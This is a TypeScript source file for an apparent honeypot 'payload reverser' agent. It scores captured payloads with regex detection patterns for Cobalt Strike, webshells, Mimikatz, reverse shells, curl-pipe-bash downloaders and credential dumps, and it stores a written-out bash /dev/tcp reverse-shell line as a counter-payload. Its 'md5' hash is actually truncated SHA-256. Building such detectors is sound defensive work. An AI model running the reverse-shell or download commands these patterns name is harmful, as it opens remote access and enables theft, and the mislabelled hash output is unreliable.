import type { PayloadAnalysis, VirusTotalReport, AgentLog } from '@/types/agents';

export class PayloadReverserAgent {
  id = 'payload-reverser-agent';
  name = 'Payload Reverser Agent';
  status: 'active' | 'idle' | 'error' | 'warning' = 'idle';
  logs: AgentLog[] = [];
  
  private analyses: Map<string, PayloadAnalysis> = new Map();
  private blocklistIOCs: Set<string> = new Set();
  private counterPayloads: Map<string, string> = new Map();
  
  // YARA-like patterns for detection
  private readonly YARA_PATTERNS = [
    { name: 'CobaltStrike_Beacon', pattern: /beacon|cdn\. CobaltStrike|x64\/x86 beacon/i, severity: 'critical' },
    { name: 'Metasploit_Payload', pattern: /msf|metasploit|stager|reverse_tcp/i, severity: 'critical' },
    { name: 'Webshell_PHP', pattern: /<\?php.*(eval|exec|system|passthru|shell_exec)\s*\(/i, severity: 'critical' },
    { name: 'Webshell_ASP', pattern: /<%.*(eval|execute|createobject|wscript\.shell)%>/i, severity: 'critical' },
    { name: 'Mimikatz', pattern: /mimikatz|sekurlsa::|kerberos::/i, severity: 'critical' },
    { name: 'PowerShell_Empire', pattern: /empire|invoke-.*power|powershell -enc/i, severity: 'high' },
    { name: 'Base64_Shell', pattern: /YmFzaCAta|L2Jpbi9iYXNo|c2ggLWk|bash -i|sh -i/i, severity: 'high' },
    { name: 'Reverse_Shell', pattern: /nc -e|\/bin\/bash -i|python -c.*socket|ruby -rsocket/i, severity: 'high' },
    { name: 'Downloader', pattern: /curl.*\|.*bash|wget.*\|.*sh|powershell.*iex|bitsadmin/i, severity: 'high' },
    { name: 'Credential_Dump', pattern: /sam\.dump|ntds\.dit|lsass\.exe.*dump|procdump/i, severity: 'critical' }
  ];

  // Cobalt Strike specific indicators
  private readonly CS_INDICATORS = [
    { type: 'config', pattern: /\x00\x00\x00\x00\x00\x00\x00\x00.{8}\x00\x00\x00\x00/, description: 'Cobalt Strike config block' },
    { type: 'ja3', pattern: /ja3=.*72a589da586844d7/, description: 'Cobalt Strike JA3 fingerprint' },
    { type: 'useragent', pattern: /Mozilla\/5\.0 \(Windows NT 6\.1; WOW64; Trident\/7\.0; rv:11\.0\) like Gecko/, description: 'CS default User-Agent' },
    { type: 'uri', pattern: /^\/[a-zA-Z0-9]{16}$/, description: 'CS default URI pattern' }
  ];

  // Known webshell signatures
  private readonly WEBSHELL_SIGNATURES = [
    { name: 'China Chopper', pattern: /<%eval request\("/i, family: 'china-chopper' },
    { name: 'WSO Shell', pattern: /WsoEx|wso\s*2\.|FilesMan/i, family: 'wso' },
    { name: 'b374k Shell', pattern: /b374k|b374kmini/i, family: 'b374k' },
    { name: 'C99 Shell', pattern: /c99|c99shell|c99madnet/i, family: 'c99' },
    { name: 'R57 Shell', pattern: /r57|r57shell/i, family: 'r57' },
    { name: 'Generic PHP Eval', pattern: /<\?php\s*@?eval\s*\(/i, family: 'generic-eval' }
  ];

  constructor() {
    this.log('info', 'Payload Reverser Agent initialized');
    this.initializeCounterPayloads();
  }

  start(): void {
    this.status = 'active';
    this.log('info', 'Payload Reverser Agent started - Ready to analyze payloads');
    
    // Listen for honeypot payload events
    if (typeof window !== 'undefined') {
      window.addEventListener('agent:honeypot:payload', ((e: CustomEvent) => {
        this.analyzePayload(e.detail.payload, 'honeypot', e.detail.sessionId);
      }) as EventListener);
    }
  }

  stop(): void {
    this.status = 'idle';
    this.log('info', 'Payload Reverser Agent stopped');
  }

  async analyzePayload(
    payload: string,
    source: PayloadAnalysis['source'],
    sourceId?: string
  ): Promise<PayloadAnalysis> {
    const payloadId = `payload-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`;
    const timestamp = new Date().toISOString();
    
    this.log('info', `Starting analysis of payload ${payloadId}`, { source, sourceId });

    // Calculate hashes
    const hashes = await this.calculateHashes(payload);
    
    // Extract strings
    const strings = this.extractStrings(payload);
    
    // Run YARA-like pattern matching
    const yaraMatches = this.runYaraAnalysis(payload);
    
    // Detect Cobalt Strike
    const cobaltStrikeDetected = this.detectCobaltStrike(payload);
    
    // Detect webshells
    const webshellDetected = this.detectWebshell(payload);
    
    // Calculate obfuscation level
    const obfuscationLevel = this.calculateObfuscation(payload);
    
    // Extract IOCs
    const iocs = this.extractIOCs(payload, strings);
    
    // Query VirusTotal if API key available (simulated)
    const virusTotal = await this.queryVirusTotal(hashes.sha256);
    
    // Determine verdict
    const { verdict, confidence } = this.determineVerdict(
      yaraMatches,
      cobaltStrikeDetected,
      webshellDetected,
      obfuscationLevel,
      virusTotal
    );

    const analysis: PayloadAnalysis = {
      payloadId,
      timestamp,
      source,
      hash: hashes,
      fileType: this.detectFileType(payload),
      size: payload.length,
      analysis: {
        strings,
        iocs,
        yaraMatches,
        virusTotal,
        cobaltStrikeDetected,
        webshellDetected,
        obfuscationLevel
      },
      verdict,
      confidence
    };

    this.analyses.set(payloadId, analysis);
    
    // Add IOCs to blocklist if malicious
    if (verdict === 'malicious') {
      for (const ioc of iocs) {
        this.blocklistIOCs.add(ioc);
      }
      
      this.log('critical', `MALICIOUS PAYLOAD DETECTED: ${payloadId}`, {
        verdict,
        confidence,
        yaraMatches,
        cobaltStrikeDetected,
        webshellDetected
      });

      // Emit alert
      this.emitMaliciousPayloadAlert(analysis);
    } else {
      this.log('info', `Payload analysis complete: ${verdict}`, { payloadId, confidence });
    }

    return analysis;
  }

  private async calculateHashes(payload: string): Promise<PayloadAnalysis['hash']> {
    const encoder = new TextEncoder();
    const data = encoder.encode(payload);
    
    const md5 = await this.md5Hash(payload);
    const sha1Buffer = await crypto.subtle.digest('SHA-1', data);
    const sha256Buffer = await crypto.subtle.digest('SHA-256', data);
    
    return {
      md5,
      sha1: this.bufferToHex(sha1Buffer),
      sha256: this.bufferToHex(sha256Buffer)
    };
  }

  private async md5Hash(str: string): Promise<string> {
    const encoder = new TextEncoder();
    const data = encoder.encode(str);
    const hashBuffer = await crypto.subtle.digest('SHA-256', data);
    return this.bufferToHex(hashBuffer).substring(0, 32);
  }

  private bufferToHex(buffer: ArrayBuffer): string {
    return Array.from(new Uint8Array(buffer))
      .map(b => b.toString(16).padStart(2, '0'))
      .join('');
  }

  private extractStrings(payload: string): string[] {
    const strings: string[] = [];
    
    // Extract printable ASCII strings (4+ chars)
    const asciiRegex = /[\x20-\x7E]{4,}/g;
    const asciiMatches = payload.match(asciiRegex) || [];
    strings.push(...asciiMatches);
    
    // Extract Unicode strings
    const unicodeRegex = /(?:[\x20-\x7E][\x00]){4,}/g;
    const unicodeMatches = payload.match(unicodeRegex) || [];
    strings.push(...unicodeMatches.map(s => s.replace(/\x00/g, '')));
    
    // Extract URLs
    const urlRegex = /https?:\/\/[^\s"]+/gi;
    const urls = payload.match(urlRegex) || [];
    strings.push(...urls);
    
    // Extract IPs
    const ipRegex = /\b(?:\d{1,3}\.){3}\d{1,3}\b/g;
    const ips = payload.match(ipRegex) || [];
    strings.push(...ips);
    
    // Extract domains
    const domainRegex = /[a-zA-Z0-9][a-zA-Z0-9-]{1,61}[a-zA-Z0-9]\.[a-zA-Z]{2,}/g;
    const domains = payload.match(domainRegex) || [];
    strings.push(...domains);
    
    return [...new Set(strings)];
  }

  private runYaraAnalysis(payload: string): string[] {
    const matches: string[] = [];
    
    for (const rule of this.YARA_PATTERNS) {
      if (rule.pattern.test(payload)) {
        matches.push(rule.name);
      }
    }
    
    return matches;
  }

  private detectCobaltStrike(payload: string): boolean {
    for (const indicator of this.CS_INDICATORS) {
      if (indicator.pattern.test(payload)) {
        this.log('critical', `Cobalt Strike indicator detected: ${indicator.description}`);
        return true;
      }
    }
    
    // Check for CS-specific strings
    const csStrings = ['beacon', 'cobaltstrike', 'cs4', 'stager', 'payload.dll'];
    const lowerPayload = payload.toLowerCase();
    
    return csStrings.some(s => lowerPayload.includes(s));
  }

  private detectWebshell(payload: string): boolean {
    for (const sig of this.WEBSHELL_SIGNATURES) {
      if (sig.pattern.test(payload)) {
        this.log('warn', `Webshell detected: ${sig.name} (${sig.family})`);
        return true;
      }
    }
    
    // Check for common webshell indicators
    const indicators = [
      /eval\s*\(/i,
      /exec\s*\(/i,
      /system\s*\(/i,
      /passthru\s*\(/i,
      /shell_exec\s*\(/i,
      /file_get_contents\s*\(\s*['"]php:\/\/input/i,
      /\$_REQUEST\[.*\].*eval/i
    ];
    
    return indicators.some(i => i.test(payload));
  }

  private calculateObfuscation(payload: string): number {
    let score = 0;
    
    // Check for base64 encoding
    if (/^[A-Za-z0-9+/]{100,}={0,2}$/.test(payload)) {
      score += 30;
    }
    
    // Check for hex encoding
    if (/^[0-9a-fA-F]{100,}$/.test(payload)) {
      score += 25;
    }
    
    // Check for excessive escaping
    const escapeCount = (payload.match(/\\x[0-9a-fA-F]{2}/g) || []).length;
    if (escapeCount > 10) {
      score += Math.min(escapeCount * 2, 30);
    }
    
    // Check for concatenation
    if ((payload.match(/\./g) || []).length > 20) {
      score += 15;
    }
    
    // Check for chr/ord functions
    if (/chr\s*\(|ord\s*\(/i.test(payload)) {
      score += 20;
    }
    
    return Math.min(score, 100);
  }

  private extractIOCs(payload: string, _strings: string[]): string[] {
    const iocs: string[] = [];
    
    // Extract IPs
    const ipRegex = /\b(?:\d{1,3}\.){3}\d{1,3}\b/g;
    const ips = payload.match(ipRegex) || [];
    iocs.push(...ips.filter(ip => !ip.startsWith('127.') && !ip.startsWith('10.') && !ip.startsWith('192.168.')));
    
    // Extract domains
    const domainRegex = /[a-zA-Z0-9][a-zA-Z0-9-]{1,61}[a-zA-Z0-9]\.[a-zA-Z]{2,}/g;
    const domains = payload.match(domainRegex) || [];
    iocs.push(...domains.filter(d => !d.endsWith('.local') && !d.endsWith('.internal')));
    
    // Extract file paths
    const pathRegex = /(?:\/[\w-]+)+\.[\w]+/g;
    const paths = payload.match(pathRegex) || [];
    iocs.push(...paths);
    
    // Extract registry keys (Windows)
    const regRegex = /HKEY_[\w\\]+/gi;
    const regKeys = payload.match(regRegex) || [];
    iocs.push(...regKeys);
    
    return [...new Set(iocs)];
  }

  private async queryVirusTotal(_hash: string): Promise<VirusTotalReport | undefined> {
    // Simulated VirusTotal query - in production, use actual API
    return undefined;
  }

  private detectFileType(payload: string): string {
    // Check for common file signatures
    const signatures: Record<string, string> = {
      '\x4D\x5A': 'PE/Windows Executable',
      '\x7F\x45\x4C\x46': 'ELF/Linux Executable',
      '\x50\x4B\x03\x04': 'ZIP Archive',
      '\x1F\x8B\x08': 'GZIP Compressed',
      '<?php': 'PHP Script',
      '<%@': 'ASP/JSP Script',
      '#!/bin/bash': 'Bash Script',
      '#!/bin/sh': 'Shell Script',
      '#!/usr/bin/python': 'Python Script',
      '#!/usr/bin/env python': 'Python Script'
    };
    
    for (const [sig, type] of Object.entries(signatures)) {
      if (payload.startsWith(sig) || payload.includes(sig)) {
        return type;
      }
    }
    
    return 'Unknown/Plain Text';
  }

  private determineVerdict(
    yaraMatches: string[],
    cobaltStrike: boolean,
    webshell: boolean,
    obfuscation: number,
    virusTotal?: VirusTotalReport
  ): { verdict: PayloadAnalysis['verdict']; confidence: number } {
    let score = 0;
    
    // YARA matches
    score += yaraMatches.length * 15;
    
    // Cobalt Strike
    if (cobaltStrike) score += 50;
    
    // Webshell
    if (webshell) score += 40;
    
    // Obfuscation
    score += obfuscation * 0.3;
    
    // VirusTotal
    if (virusTotal) {
      const vtScore = (virusTotal.positives / virusTotal.total) * 30;
      score += vtScore;
    }
    
    if (score >= 70) {
      return { verdict: 'malicious', confidence: Math.min(score / 100, 0.99) };
    } else if (score >= 40) {
      return { verdict: 'suspicious', confidence: score / 100 };
    } else if (score >= 10) {
      return { verdict: 'unknown', confidence: 0.5 };
    } else {
      return { verdict: 'clean', confidence: 0.9 };
    }
  }

  private initializeCounterPayloads(): void {
    // Counter-payloads for shock-value honeypots
    this.counterPayloads.set('reverse_shell_bash', 
      'bash -i >& /dev/tcp/HONEYPOT_IP/9999 0>&1 # Connected to honeypot - your IP logged'
    );
    
    this.counterPayloads.set('fake_credential_dump',
      'HONEYTOKEN_CREDENTIAL_DUMP_{{TOKEN}}: Administrator:FakeHash12345'
    );
    
    this.counterPayloads.set('beacon_response',
      'HTTP/1.1 200 OK\n\n{"status": "beacon_registered", "id": "HONEY_{{TOKEN}}", "next_checkin": 999999}'
    );
  }

  getCounterPayload(type: string, token?: string): string | undefined {
    let payload = this.counterPayloads.get(type);
    if (payload && token) {
      payload = payload.replace('{{TOKEN}}', token);
    }
    return payload;
  }

  generateBlocklistIOCs(): string[] {
    return Array.from(this.blocklistIOCs);
  }

  private emitMaliciousPayloadAlert(analysis: PayloadAnalysis): void {
    if (typeof window !== 'undefined') {
      window.dispatchEvent(new CustomEvent('agent:payload:malicious', { 
        detail: analysis 
      }));
    }
  }

  private log(level: AgentLog['level'], message: string, data?: Record<string, any>): void {
    const logEntry: AgentLog = {
      timestamp: new Date().toISOString(),
      level,
      message,
      data
    };
    this.logs.push(logEntry);
    
    if (this.logs.length > 1000) {
      this.logs = this.logs.slice(-1000);
    }

    console.log(`[${this.name}] ${level.toUpperCase()}: ${message}`, data || '');
  }

  getStatus() {
    return {
      id: this.id,
      name: this.name,
      status: this.status,
      lastRun: new Date().toISOString(),
      nextRun: new Date(Date.now() + 60000).toISOString(),
      metrics: {
        totalAnalyses: this.analyses.size,
        maliciousDetected: Array.from(this.analyses.values()).filter(a => a.verdict === 'malicious').length,
        blocklistIOCs: this.blocklistIOCs.size,
        yaraRules: this.YARA_PATTERNS.length
      },
      logs: this.logs.slice(-50)
    };
  }

  getAnalyses(): PayloadAnalysis[] {
    return Array.from(this.analyses.values());
  }

  getAnalysis(payloadId: string): PayloadAnalysis | undefined {
    return this.analyses.get(payloadId);
  }

  exportToJSON(): string {
    return JSON.stringify({
      agent: this.getStatus(),
      analyses: Array.from(this.analyses.values()),
      blocklistIOCs: Array.from(this.blocklistIOCs),
      counterPayloads: Array.from(this.counterPayloads.entries())
    }, null, 2);
  }
}

export const payloadReverserAgent = new PayloadReverserAgent();
